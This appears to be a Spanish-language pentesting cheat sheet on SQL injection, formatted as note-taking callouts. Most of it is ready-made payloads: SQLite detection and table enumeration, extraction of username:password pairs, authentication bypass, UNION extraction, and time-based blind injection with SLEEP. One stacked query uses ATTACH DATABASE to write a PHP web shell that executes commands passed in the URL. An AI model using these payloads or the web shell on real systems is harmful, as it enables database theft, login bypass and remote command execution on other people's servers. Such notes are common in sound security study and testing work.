.
> [!tip]- 🔍 Detección | `Confirmar si el parámetro es vulnerable a inyección SQL`
> ```sql
> '                                                /* Comillas simples */
> ' OR 1=1-- -                                     /* OR verdadero */
> ' UNION SELECT NULL,sqlite_version(),NULL-- -    /* Versión de SQLite */
> ```

> [!tip]- 📦 Enumeración de Tablas | `Listar tablas y sus sentencias SQL de creación`
> ```sql
> ' UNION SELECT NULL,GROUP_CONCAT(name),NULL FROM sqlite_master WHERE type='table'-- -  /* Listar tablas */
> ' UNION SELECT NULL,GROUP_CONCAT(sql),NULL FROM sqlite_master-- -  /* SQL de creación */
> ```

> [!tip]- 📋 Enumeración de Columnas | `Obtener estructura de una tabla específica`
> ```sql
> ' UNION SELECT NULL,sql,NULL FROM sqlite_master WHERE name='TABLE_NAME'-- -  /* Ver estructura de TABLE_NAME */
> ```

> [!tip]- 💾 Extracción de Datos | `Extraer datos de las tablas objetivo`
> ```sql
> ' UNION SELECT NULL,GROUP_CONCAT(username||':'||password),NULL FROM users-- -  /* Datos con GROUP_CONCAT */
> ```

> [!tip]- 📄 Lectura de Archivos | `Escribir archivos al sistema a través de ATTACH DATABASE`
> ```sql
> '; ATTACH DATABASE '/var/www/html/shell.php' AS shell; CREATE TABLE shell.pwn (data text); INSERT INTO shell.pwn VALUES ('<?php system($_GET["cmd"]); ?>');-- -  /* Escribir webshell */
> ```}



Aquí está estructurado en el mismo formato de callouts:
> [!tip]- 📖 Definición | `SQL Injection (SQLi) es una vulnerabilidad que permite interferir con consultas SQL`
> 
> **Impacto:**
> - Lectura completa de la base de datos (usuarios, contraseñas, datos sensibles)
> - Modificación o eliminación de datos
> - Bypass de autenticación
> - Ejecución de comandos en el sistema operativo (en ciertos DBMS)
> - Exfiltración masiva de datos personales

> [!tip]- 🔐 SQLi de Autenticación Bypass | `Al inyectar ' OR 1=1 -- en el campo de usuario, la condición siempre es verdadera`
> ```sql
> -- Consulta original
> SELECT * FROM users WHERE username = 'INPUT' AND password = 'INPUT';
>
> -- Payload del atacante en el campo username:
> ' OR 1=1 --
>
> -- Consulta resultante
> SELECT * FROM users WHERE username = '' OR 1=1 --' AND password = '';
> ```

> [!tip]- 🔗 SQLi UNION para Extraer Datos | `UNION permite combinar resultados de la consulta original con una consulta personalizada`
> ```js
> # URL vulnerable
> https://ejemplo.com/productos?id=1
>
> # Payload UNION
> https://ejemplo.com/productos?id=1 UNION SELECT username, password, email FROM users--
>
> # Primero hay que determinar el número de columnas:
> ?id=1 ORDER BY 3-- (si funciona, hay al menos 3 columnas)
> ```

> [!tip]- 🦯 Blind SQLi Basado en Tiempo | `Cuando no hay errores ni resultados visibles, se usan retardos (SLEEP) para inferir datos`
> ```sql
> # El atacante infiere datos por el tiempo de respuesta
> ?id=1 AND IF(SUBSTRING(@@version,1,1)='5', SLEEP(5), 0)--
>
> # Si la respuesta tarda 5 segundos, la primera letra de la versión es '5'
> # Se repite carácter por carácter para extraer información
> ```




